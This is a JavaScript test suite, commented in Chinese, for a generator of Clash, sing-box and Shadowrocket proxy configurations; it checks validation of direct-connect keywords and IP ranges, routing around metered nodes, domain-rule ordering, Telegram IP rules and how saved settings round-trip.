  ok(ri > 0 && S.indexOf('DOMAIN-SUFFIX,x.liblib.example,🚀 节点选择') < ri && ri < S.findIndex(l => /^DOMAIN-SUFFIX,youtube\.com,/.test(l)), 'Shadowrocket 生成同样的规则，顺序一致')

  // 生成时再筛一遍：备份恢复、直接改 KV 带进来的脏数据不能生成坏规则或误伤一片
  const dirty = T.genClash(false, [], P, LIB, T.DEFAULT_NODES, { ...st, directKeywords: ['ai', 'a,b', 'LIBLIB', 'liblib', '', null, 'cdn example'] })
  const got = dirty.split('\n').filter(l => /,DIRECT$/.test(l) && /DOMAIN-KEYWORD/.test(l)).map(l => l.trim())
  ok(got.join('|') === '- DOMAIN-KEYWORD,liblib,DIRECT|- DOMAIN-KEYWORD,example,DIRECT', '脏数据被筛掉：太短的、带逗号的丢掉，大小写去重：' + got.join('|'))
  ok(!/DOMAIN-KEYWORD/.test(T.genClash(false, [], P, LIB, T.DEFAULT_NODES, { ...st, directKeywords: 'liblib' }).split('\nrules:\n')[1].split('\n').slice(0, 12).join('\n')), '字段不是数组时不生成，也不抛异常')
  const none = T.genClash(false, up, P, LIB, OWN, SET)
  ok(!/DOMAIN-KEYWORD,[^,\n]+,DIRECT/.test(none) && !/DOMAIN-KEYWORD,[^,\n]+,DIRECT/.test(T.genSR(false, up, P, LIB, OWN, SET)), '老配置里没有这个字段时不凭空多出规则')
  ok(!JSON.parse(T.genSB(up, P, LIB, OWN, SET)).route.rules.some(r => r.outbound === 'direct-out' && r.domain_keyword), 'sing-box 同样不多出规则')

  // 脏词读出来就筛掉：DNS 编辑器是把整份设置原样提交回去的，带着脏词会被拒，DNS 也跟着存不了
  KV['settings'] = JSON.stringify({ ...st, directKeywords: ['ai', 'LibLib', 'https://x'] })
  const raw = await call70('/api/settings')
  ok(kws(raw) === 'liblib', '读出来时已筛掉不合格的词：' + kws(raw))
  ok((await call70('/api/settings', { ...raw.body.settings, dns: { ...raw.body.settings.dns, ipv6: false } })).status === 200, '整份原样提交回去（DNS 编辑器的存法）不被拒')

  // 规则测试：走真实接口，说明命中的是站点设置里的关键词
  KV['settings'] = JSON.stringify(st)
  const m = await call70('/api/match', { q: 'https://www.liblib.tv/models' })
  ok(m.body.ok && m.body.target === 'DIRECT' && m.body.type === 'DOMAIN-KEYWORD' && (m.body.src || {}).kind === 'directKw', '规则测试命中关键词，来源标成「直连关键词」：' + JSON.stringify(m.body.src))
  // 关键词和某个直连域名写得一样时，只比值会把来源认成直连域名
  const same = { ...st, directDomains: ['liblib.tv'], directKeywords: ['liblib.tv'], proxyDomains: [] }
  KV['settings'] = JSON.stringify(same)
  const m2 = T.matchRules(T.genClash(false, [], P, LIB, T.DEFAULT_NODES, same), 'liblib.tv.cdn.example.com')
  ok(m2.type === 'DOMAIN-KEYWORD' && (await T.ruleSource(m2, { policies: 'inherit', pols: 'all' })).kind === 'directKw', '与直连域名同名时来源也不认错')

  const ui = T.adminHTML(true, true)
  ok(/id="stkw"/.test(ui) && /directKeywords: lines2\('#stkw'\)/.test(ui), '设置弹窗里有关键词输入框，保存时会提交')
  ok(/row\('直连关键词', list\(st\.directKeywords\)\)/.test(ui), '设置页列出已填的关键词')
  ok(/至少要 4 个字符/.test(ui), '界面写明长度下限，与服务端是同一个常量')
  ok(/\/关键词\/\.test\(r\.msg/.test(ui), '服务端拒收时错误显示在关键词输入框旁')
  ok(/src\.kind === 'directKw'/.test(ui), '规则测试页能说明来源')
  ok(/没有点，会被当成顶级域名/.test(ui) && /b\.__tld !== tld\.join\(\)/.test(ui), '直连域名里新填了不带点的词会提醒一次，指向关键词')
  restore()
}

sec('86. 站点设置的直连 IP 支持网段')
{
  // 内网、组网工具的地址段一条网段就能覆盖，不必一个个列 IP。以前只认单个 IPv4：
  // 前端直接拒收网段；绕过前端提交的，服务端还会悄悄滤掉、照样回「保存成功」
  const restore = keep70(['settings'])
  const save = body => call70('/api/settings', { domain: '', directDomains: [], ...body })
  const ips = r => String(((r.body || {}).settings || {}).directIPs || '')
  const r1 = await save({ directIPs: ['203.0.113.10', ' 198.51.100.0/24 ', '10.0.0.0/8', '203.0.113.10/32'] })
  ok(r1.status === 200 && ips(r1) === '203.0.113.10,198.51.100.0/24,10.0.0.0/8', '单个地址与网段都能存，/32 当成同一个地址去重：' + ips(r1))
  for (const [x, re, why] of [
    ['10.64.1.0/10', /要写成 10\.64\.0\.0\/10/, '主机位不为 0：拒收并给出正确写法'],
    ['10.0.0.0/7', /网段太大/, '前缀小于 /8：拒收'],
    ['0.0.0.0/0', /网段太大/, '整个 IPv4 空间：拒收'],
    ['203.0.113.256', /不是合法的 IPv4/, '越界的段：拒收'],
    ['10.0.0.010', /不是合法的 IPv4/, '前导 0（mihomo 解析不了，整份配置作废）：拒收'],
    ['10.0.0.0/33', /不是合法的 IPv4/, '前缀超过 32：拒收'],
    ['2001:db8::/32', /不是合法的 IPv4/, 'IPv6：拒收'],
  ]) {
    const r = await save({ directIPs: ['203.0.113.10', x] })
    ok(r.status === 400 && r.body.msg.includes('「' + x + '」') && /IP/.test(r.body.msg) && re.test(r.body.msg), why + '：' + r.body.msg)
  }
  ok(String(JSON.parse(KV['settings']).directIPs) === ips(r1), '被拒的几次都没有写进 KV，也没有悄悄丢掉某一条')

  // 三种格式都生成：单个地址补成 /32，网段原样
  const st = { ...T.DEFAULT_SETTINGS, domain: 'sub.example.com', directDomains: [], directIPs: ['203.0.113.10', '198.51.100.0/24'], proxyDomains: [] }
  const cy = T.genClash(false, up, P, LIB, OWN, st)
  const L = cy.split('\n').map(l => l.trim())
  ok(L.includes('- IP-CIDR,203.0.113.10/32,DIRECT,no-resolve') && L.includes('- IP-CIDR,198.51.100.0/24,DIRECT,no-resolve'), 'Clash 生成单个地址与网段两条规则')
  if (yaml) { const d = yaml.load(cy); ok(clashRefs(d).length === 0, 'YAML 合法、无悬空引用') }
  const hit = T.matchRules(cy, '198.51.100.77')
  ok(hit.target === 'DIRECT' && hit.value === '198.51.100.0/24', '网段里的地址命中网段那条：' + hit.rule)
  ok(T.matchRules(cy, '192.0.2.1').value !== '198.51.100.0/24', '网段外的地址不命中')
  const sbText = T.genSB(up, P, LIB, OWN, st)
  sbOk('sing-box 结构校验', sbText)
  const sbIP = s => (JSON.parse(s).route.rules.find(r => r.ip_cidr && r.outbound === 'direct-out') || {}).ip_cidr
  ok(String(sbIP(sbText)) === '203.0.113.10/32,198.51.100.0/24', 'sing-box 的 ip_cidr 同样两条：' + sbIP(sbText))
  const S = T.genSR(false, up, P, LIB, OWN, st).split('\n')
  ok(S.includes('IP-CIDR,203.0.113.10/32,DIRECT,no-resolve') && S.includes('IP-CIDR,198.51.100.0/24,DIRECT,no-resolve'), 'Shadowrocket 同样两条')

  // 生成时再筛一遍：备份恢复、直接改 KV 带进来的脏数据不能生成坏规则 ——
  // 一条解析不了的 IP-CIDR 会让 mihomo 拒掉整份配置。Shadowrocket 以前完全不筛，原样往外写
  const dirty = { ...st, directIPs: ['198.51.100.0/24', '203.0.113.999', '10.64.1.0/10', '0.0.0.0/0', '203.0.113.10/32', '203.0.113.10', null, '', 'x'] }
  const want = 'IP-CIDR,198.51.100.0/24,DIRECT,no-resolve|IP-CIDR,203.0.113.10/32,DIRECT,no-resolve'
  const own = l => /^IP-CIDR,.*,DIRECT,/.test(l) && !/^IP-CIDR,(127\.0\.0\.1|::1)\//.test(l) && !T.PRIVATE_NETS.some(n => l.startsWith('IP-CIDR,' + n + ','))
  const cRules = T.genClash(false, up, P, LIB, OWN, dirty).split('\n').map(l => l.trim().replace(/^- /, '')).filter(own)
  ok(cRules.join('|') === want, 'Clash：脏数据被筛掉、/32 去重：' + cRules.join('|'))
  const sRules = T.genSR(false, up, P, LIB, OWN, dirty).split('\n').filter(own)
  ok(sRules.join('|') === want, 'Shadowrocket：同样筛掉：' + sRules.join('|'))
  ok(String(sbIP(T.genSB(up, P, LIB, OWN, dirty))) === '198.51.100.0/24,203.0.113.10/32', 'sing-box：同样筛掉')

  // 脏数据读出来就筛掉：DNS 编辑器是把整份设置原样提交回去的，带着坏 IP 会被拒，DNS 也跟着存不了
  KV['settings'] = JSON.stringify(dirty)
  const raw = await call70('/api/settings')
  ok(ips(raw) === '198.51.100.0/24,203.0.113.10', '读出来时已筛掉不合格的条目：' + ips(raw))
  ok((await call70('/api/settings', { ...raw.body.settings, dns: { ...raw.body.settings.dns, ipv6: false } })).status === 200, '整份原样提交回去（DNS 编辑器的存法）不被拒')

  // 规则测试：走真实接口，说明命中的是站点设置里的直连 IP
  KV['settings'] = JSON.stringify(st)
  const m = await call70('/api/match', { q: '198.51.100.77' })
  ok(m.body.ok && m.body.target === 'DIRECT' && m.body.type === 'IP-CIDR' && (m.body.src || {}).kind === 'directIP', '规则测试命中网段，来源标成「直连 IP」：' + JSON.stringify(m.body.src))
  ok(((await call70('/api/match', { q: '203.0.113.10' })).body.src || {}).kind === 'directIP', '单个地址照旧认得出来源')

  const ui = T.adminHTML(true, true)
  ok(/每行一个，可填网段/.test(ui) && ui.includes('前缀至少要 /' + T.CIDR_MIN), '设置弹窗写明能填网段和前缀下限，与服务端是同一个常量')
  ok(/\/IP\/\.test\(r\.msg/.test(ui), '服务端拒收时错误显示在 IP 输入框旁')
  restore()
}

sec('87. 限量节点：没点名它的流量一律不走它')
{
  const O = { us: { ...OWN.usV2, name: '限量-美国', metered: true }, hk: { ...OWN.usH, name: '自建-香港' } }
  const pol = (id, target, strict, presets, domains = []) => ({ id, name: id, target, strict, presets, domains, keywords: [], processes: [], enabled: true })
  const PP = [pol('下载', 'all', false, ['download']), pol('AI', 'own:us', true, ['ai']), pol('币', 'own:us', false, ['crypto']), pol('混选严格', ['all', 'own:us', 'own:hk'], true, ['openai']), pol('混选', ['all', 'own:us'], false, ['google']), pol('全部加地区', ['all', 'region:jp'], false, ['youtube']),
    pol('社交', 'region:jp', false, ['social']), pol('没这个地区', 'region:zz', false, [], ['zz.example']), pol('苹果', 'direct', false, ['apple']), pol('其它', 'all', false, ['misc'])]
  const st = { ...T.DEFAULT_SETTINGS, proxyDomains: ['relay.example.org'] }
  const M = '🚀 节点选择', A = '♻️ 自动选择', W = '🌊 不限量线路', X = '限量-美国'
  const ups = up.map((n, i) => i === 0 ? { ...n, raw: '香港原生IP-1|勿跑大流量' } : n)

  const c = yaml.load(T.genClash(false, ups, PP, LIB, O, st)), g = Object.fromEntries(c['proxy-groups'].map(x => [x.name, x.proxies]))
  const rule = v => c.rules.find(r => r.split(',')[1] === v)
  ok(c.rules[c.rules.length - 1] === 'MATCH,' + W, '兜底不再是「🚀 节点选择」：' + c.rules[c.rules.length - 1])
  ok(rule('relay.example.org') === 'DOMAIN-SUFFIX,relay.example.org,' + W, '强制代理的域名也走不限量线路')
  ok(g[W][0] === A && !g[W].includes(X) && g[W][g[W].length - 1] === M, '不限量线路：默认自动选择，没有限量节点，「🚀 节点选择」排最后备用')
  ok(!g[A].includes(X) && g[A].join() === ups.filter(n => !/勿跑/.test(n.raw)).map(n => n.name).join() && g[A].length < ups.length, '自动选择：不含限量节点，也不含注明勿跑大流量的机场节点')
  ok(!g[A].includes('自建-香港') && g[W].includes('自建-香港'), '没标限量的自有节点不参与自动选择，但可以手动选')
  ok(yaml.load(T.genClash(false, [], PP, LIB, O, st))['proxy-groups'].find(x => x.name === A).proxies.join() === '自建-香港', '没有机场节点时，自动选择退到其它自有节点')
  ok(g[W].includes(ups[0].name), '注明勿跑大流量的节点仍可手动选')
  for (const k of ['下载', '社交', '没这个地区', '苹果', '其它']) ok(!g[k].includes(X) && !g[k].includes(M), `「${k}」的候选里没有限量节点，客户端记住的旧选择会失效`)
  ok(g['下载'][0] === W && g['没这个地区'][0] === W && /日本/.test(g['社交'][0]) && g['苹果'][0] === 'DIRECT', '默认项：全部与失效地区走不限量线路，地区和直连不变')
  ok(String(g['AI']) === X, '严格策略照旧只有它点名的限量节点')
  ok(g['币'][0] === X && g['币'].includes(M), '非严格但点了名的策略，候选与以前一样')
  ok(g['混选严格'].join() === [M, X, '自建-香港'].join() && g['混选'][0] === M && g['混选'][1] === X && !g['混选'].includes(W), '「全部」和限量节点一起选：默认项仍是「🚀 节点选择」，出口不会悄悄变成机场')
  ok(g['全部加地区'][0] === W && /日本/.test(g['全部加地区'][1]) && !g['全部加地区'].includes(M), '「全部」和地区一起选：走不限量线路')
  ok(g[M][0] === X, '「🚀 节点选择」本身不变')
  ok(yaml.load(T.genClash(true, ups, PP, LIB, O, st)).rules.slice(-1)[0] === 'MATCH,DIRECT', '黑名单模式照旧兜底直连')

  const b = JSON.parse(T.genSB(ups, PP, LIB, O, st)), t = Object.fromEntries(b.outbounds.map(o => [o.tag, o]))
  ok(b.route.final === W && t[W].outbounds[0] === A && !t[A].outbounds.includes(X), 'sing-box：final 与自动选择同样避开限量节点')
  ok(!t['其它'].outbounds.includes(X) && !t['其它'].outbounds.includes(M) && String(t['AI'].outbounds) === X && t['混选严格'].outbounds[0] === M && t['混选'].outbounds[0] === M, 'sing-box：策略组同样')
  const tags = new Set(b.outbounds.map(o => o.tag))
  ok(b.outbounds.every(o => (o.outbounds || []).every(x => tags.has(x))) && b.route.rules.every(r => !r.outbound || tags.has(r.outbound)), 'sing-box：没有悬空引用')

  const sr = T.genSR(false, ups, PP, LIB, O, st).split('\n'), sg = k => (sr.find(l => l.startsWith(k + ' = ')) || '').split(' = ')[1] || ''
  ok(sr[sr.length - 1] === 'FINAL,' + W && sg(W).startsWith('select, ' + A) && !sg(A).includes(X), 'Shadowrocket：FINAL 与自动选择同样避开限量节点')
  ok(sg('其它').startsWith('select, ' + W) && !sg('其它').includes(M) && sg('AI') === 'select, ' + X && sg('币').includes(M) && sg('混选严格').startsWith('select, ' + M) && sg('混选').startsWith('select, ' + M), 'Shadowrocket：策略组同样')

  // 没有限量节点，或者没有别的线路可走，都和以前一字不差
  const plain = { us: { ...O.us, metered: undefined }, hk: O.hk }
  ok(!T.genClash(false, ups, PP, LIB, plain, st).includes(W) && !T.genSB(ups, PP, LIB, plain, st).includes(W) && !T.genSR(false, ups, PP, LIB, plain, st).includes(W), '没有限量节点时不出现这一组')
  ok(T.genClash(false, [], PP, LIB, { us: O.us }, st) === T.genClash(false, [], PP, LIB, { us: plain.us }, st), '只剩限量节点可用时按原方式生成，不会断网')

  // 从限量节点中转，一样吃它的流量
  const land = { ...up[1], key: 'k::land' }
  const viaX = T.openLine(O, up, [{ name: '链-限量', via: X }, { name: '链-香港', via: '自建-香港' }, { name: '链-默认', via: M }])
  ok(!viaX.nodes.includes('链-限量') && !viaX.nodes.includes('链-默认') && viaX.nodes.includes('链-香港'), '经限量节点中转的链式节点也算限量')
  const cc = yaml.load(T.genClash(false, up, [pol('走链', 'chain:c1', false, ['ai'])], LIB, O, st, [{ id: 'c1', name: '链-限量', via: 'own:us', out: 'k::land', enabled: true }], [land]))
  ok(cc['proxy-groups'].find(x => x.name === '走链').proxies[0] === '链-限量', '点名链式节点的策略照旧')
}

sec('88. 越具体的域名越优先，盖住的不再输出')
{
  const pol = (name, domains) => ({ id: name, name, target: 'all', strict: false, presets: [], domains, keywords: [], processes: [], enabled: true })
  const st = { ...T.DEFAULT_SETTINGS, domain: 'sub.example.com', directDomains: ['nas.example.com'], proxyDomains: ['relay.example.com'] }
  const PP = [pol('甲', ['a.b.example.net', 'b.example.net', 'x.relay.example.com']), pol('乙', ['c.b.example.net', 'b.example.net', 'example.net', 'notb.example.net', 'sub.example.com', 'own.example.org'])]
  const want = ['relay.example.com,🚀 节点选择', 'sub.example.com,DIRECT', 'nas.example.com,DIRECT', 'c.b.example.net,乙', 'b.example.net,甲', 'example.net,乙', 'own.example.org,乙']
  const loc = d => T.LOCAL_SUFFIX.includes(d.split(',')[0])
  const got = T.genClash(false, up, PP, LIB, OWN, st).split('\n').filter(l => /DOMAIN-SUFFIX/.test(l)).map(l => l.split('DOMAIN-SUFFIX,')[1]).filter(x => !loc(x))
  ok(got.join('|') === want.join('|'), 'Clash：子域名提到盖住它的大域名之前，完全重复的只留一条：' + got.join('|'))
  const gs = T.genSR(false, up, PP, LIB, OWN, st).split('\n').filter(l => /^DOMAIN-SUFFIX/.test(l)).map(l => l.slice(14)).filter(x => !loc(x))
  ok(gs.join('|') === want.join('|'), 'Shadowrocket：同样')
  const sb = JSON.parse(T.genSB(up, PP, LIB, OWN, st)).route.rules.filter(r => r.domain_suffix).flatMap(r => r.domain_suffix).filter(x => !loc(x))
  ok(sb.join('|') === want.map(x => x.split(',')[0]).join('|'), 'sing-box：同样')

  // 不管策略怎么排，命中的都应该是写得最具体的那条；写得一样的归靠前的策略。
  // 期望值用最直白的方式另算一遍，和生成出来的规则逐个域名对拍
  const expect = (pols, h) => {
    let best = null
    pols.forEach((p, i) => T.policyDomains(p, LIB).forEach(d => {
      if ((h === d || h.endsWith('.' + d)) && (!best || d.length > best.d.length)) best = { d, n: p.name }
    }))
    return best && best.n
  }
  const same = (pols, hosts) => {
    const y = T.genClash(false, up, pols, LIB, OWN, { ...T.DEFAULT_SETTINGS })
    return hosts.filter(h => { const m = T.matchRules(y, h); return expect(pols, h) && m.type !== 'DOMAIN-KEYWORD' && m.target !== expect(pols, h) })
  }
  const all = [...new Set(T.DEFAULT_POLICIES.flatMap(p => T.policyDomains(p, LIB)))].flatMap(d => [d, 'zz.' + d])
  let bad = same(T.DEFAULT_POLICIES, all)
  ok(!bad.length, '内置策略：每个域名都命中写得最具体的那条' + (bad.length ? '：' + bad.slice(0, 3) : ''))
  bad = same([...T.DEFAULT_POLICIES].filter(p => p.target !== 'reject').reverse(), all)
  ok(!bad.length, '把内置策略整个倒过来排，也一样' + (bad.length ? '：' + bad.slice(0, 3) : ''))
  let seed = 7
  const rnd = n => (seed = (seed * 1103515245 + 12345) % 2147483648) % n
  const labels = ['a', 'b', 'c'], bads = []
  for (let k = 0; k < 150; k++) {
    const dom = () => Array.from({ length: rnd(4) }, () => labels[rnd(3)]).concat('t.example').join('.')
    const pols = Array.from({ length: 4 }, (_, i) => pol('策' + i, Array.from({ length: 1 + rnd(5) }, dom)))
    bads.push(...same(pols, Array.from({ length: 30 }, dom)))
  }
  ok(!bads.length, '随机 150 组策略对拍：没有一条因为先后顺序失效' + (bads.length ? '：' + bads.slice(0, 3) : ''))

  const y2 = T.genClash(false, up, [{ ...pol('拦截', ['ads.example.net']), target: 'reject', keywords: ['stun'] }, pol('后面', ['ok.ads.example.net', 'stun.example.org', 'example.net'])], LIB, OWN, { ...T.DEFAULT_SETTINGS })
  ok(T.matchRules(y2, 'ok.ads.example.net').target === '拦截' && T.matchRules(y2, 'stun.example.org').target === '拦截' && T.matchRules(y2, 'www.example.net').target === '后面', '「拒绝」类策略不会被后面更具体的域名绕开')
  const y3 = T.genClash(false, up, [{ ...pol('币', []), keywords: ['binance'] }, pol('后面', ['docs.binance.example'])], LIB, OWN, { ...T.DEFAULT_SETTINGS })
  ok(T.matchRules(y3, 'docs.binance.example').target === '后面' && T.matchRules(y3, 'www.binance.example').target === '币', '写明的域名优先于前面策略的关键词')
  const y4 = T.genClash(false, up, [pol('家', ['nas.lan'])], LIB, OWN, { ...T.DEFAULT_SETTINGS })
  ok(T.matchRules(y4, 'nas.lan').target === '家' && T.matchRules(y4, 'printer.lan').target === 'DIRECT' && T.matchRules(y4, 'mac.local').target === 'DIRECT', '局域网名字直连，单独写了策略的以策略为准')
}

sec('88b. Telegram 按 IP 连接也能命中')
{
  const st = { ...T.DEFAULT_SETTINGS }
  const y = T.genClash(false, up, T.DEFAULT_POLICIES, LIB, OWN, st)
  // 测试里不写死公网 IP：取每个 IPv4 网段里的一个地址
  const dc = T.PRESETS.telegram.ips.filter(x => !x.includes(':')).map(x => x.replace(/\d+\/\d+$/, '9'))
  ok(dc.length === 9 && dc.every(ip => T.matchRules(y, ip).target === '✈️ Telegram') && T.matchRules(y, '203.0.113.9').type === 'MATCH', 'Clash：数据中心网段走 Telegram 组')
  ok(/IP-CIDR6,2001:67c:4e8::\/48,✈️ Telegram,no-resolve/.test(y), 'Clash：IPv6 网段也在')
  const r = JSON.parse(T.genSB(up, T.DEFAULT_POLICIES, LIB, OWN, st)).route.rules.find(x => (x.ip_cidr || []).includes('149.154.160.0/20'))
  ok(r && r.outbound === '✈️ Telegram', 'sing-box：同样')
  const s = T.genSR(false, up, T.DEFAULT_POLICIES, LIB, OWN, st)
  ok(/IP-CIDR,149\.154\.160\.0\/20,✈️ Telegram,no-resolve/.test(s) && !/IP-CIDR,2001:/.test(s), 'Shadowrocket：只写 IPv4 网段')
  const custom = { ...LIB, telegram: { name: 'Telegram', domains: ['t.me'] } }
  ok(T.matchRules(T.genClash(false, up, T.DEFAULT_POLICIES, custom, OWN, st), dc[0]).target === '✈️ Telegram', '改过这个域名集，网段也不会丢')
}

sec('89. 下载与国内服务的默认归属')
{
  const y = T.genClash(false, up, T.DEFAULT_POLICIES, LIB, OWN, { ...T.DEFAULT_SETTINGS })
  const to = h => T.matchRules(y, h).target
  ok(to('dl.google.com') === '📦 直连下载' && to('r1---sn-abc.gvt1.com') === '📦 直连下载', 'Chrome 安装包不跟着 Google 的出口走')
  ok(to('us.aws.cdn.hf.co') === '⬇️ 大文件下载' && to('huggingface.co') === '⬇️ 大文件下载', '模型下载不跟着 AI 的出口走')
  ok(to('release-assets.githubusercontent.com') === '⬇️ 大文件下载' && to('raw.githubusercontent.com') === '⚙️ 开发者', 'GitHub 附件算下载，网页和源码仍归开发者')
  ok(['storage.googleapis.com', 'play.googleapis.com', 'cloudcode-pa.googleapis.com', 'accounts.google.com'].every(h => to(h) === '🔍 Google'), 'Google 账号与 Gemini 的域名仍在同一个出口')
  ok(['deepseek.com', 'moonshot.cn', 'bigmodel.cn'].every(d => !LIB.ai.domains.includes(d)), '国内能直连的 AI 不再绕境外')
  ok(['172.20.0.5', '100.64.0.9', '169.254.1.1', '10.1.1.1', '192.168.1.1'].every(ip => T.matchRules(y, ip).target === 'DIRECT') && T.matchRules(y, '203.0.113.9').type === 'MATCH', '内网地址直连，公网地址不受影响')
}

sec('90. 限量标记的保存')
{
  const restore = keep70(['policies', 'nodes'])
  KV['policies'] = JSON.stringify([{ id: 'a', name: 'AI', target: 'own:us', strict: true, presets: ['ai'], domains: [], keywords: [], processes: [], enabled: true }])
  const n = { name: '美国', type: 'anytls', s: '203.0.113.10', p: 443, u: 'pw', sni: '', metered: true }
  let r = await call70('/api/own', { own: { us: n } })
  ok(r.body.ok && r.body.own.us.metered === true, '保存后保留限量标记')
  r = await call70('/api/policies')
  ok(String(r.body.metered) === '美国' && /不限量线路/.test(r.body.targets[0].label) && r.body.dlPols.length === 2, '策略页拿得到限量节点与下载策略模板')
  r = await call70('/api/own', { own: { us: { ...n, metered: false } } })
  ok(r.body.ok && !('metered' in r.body.own.us), '关掉后不留痕迹')
  r = await call70('/api/policies')
  ok(!r.body.metered.length && /全部/.test(r.body.targets[0].label), '没有限量节点时目标名称照旧')
  restore()
}

console.log(`\n${'='.repeat(46)}\n通过 ${pass} · 失败 ${fail}\n${'='.repeat(46)}`)
process.exit(fail ? 1 : 0)

})()


sec('targetList / own-node orphan (multi-target)')
{
  const pol = { name: 'OpenAI', target: ['own:usV2', 'region:us'] }
  const bad = String(pol.target).startsWith('own:') && !OWN[String(pol.target).slice(4)]
  ok(bad === true, '旧写法会对多目标策略误判悬空')
  const refs = []
  for (const tg of T.targetList(pol)) {
    if (String(tg).startsWith('own:')) refs.push(String(tg).slice(4))
  }
  ok(refs.length === 1 && refs[0] === 'usV2', 'targetList 只抽出 own:usV2')
  ok(!!OWN[refs[0]], '抽出的 key 在自有节点表里存在，不应拦保存')
}

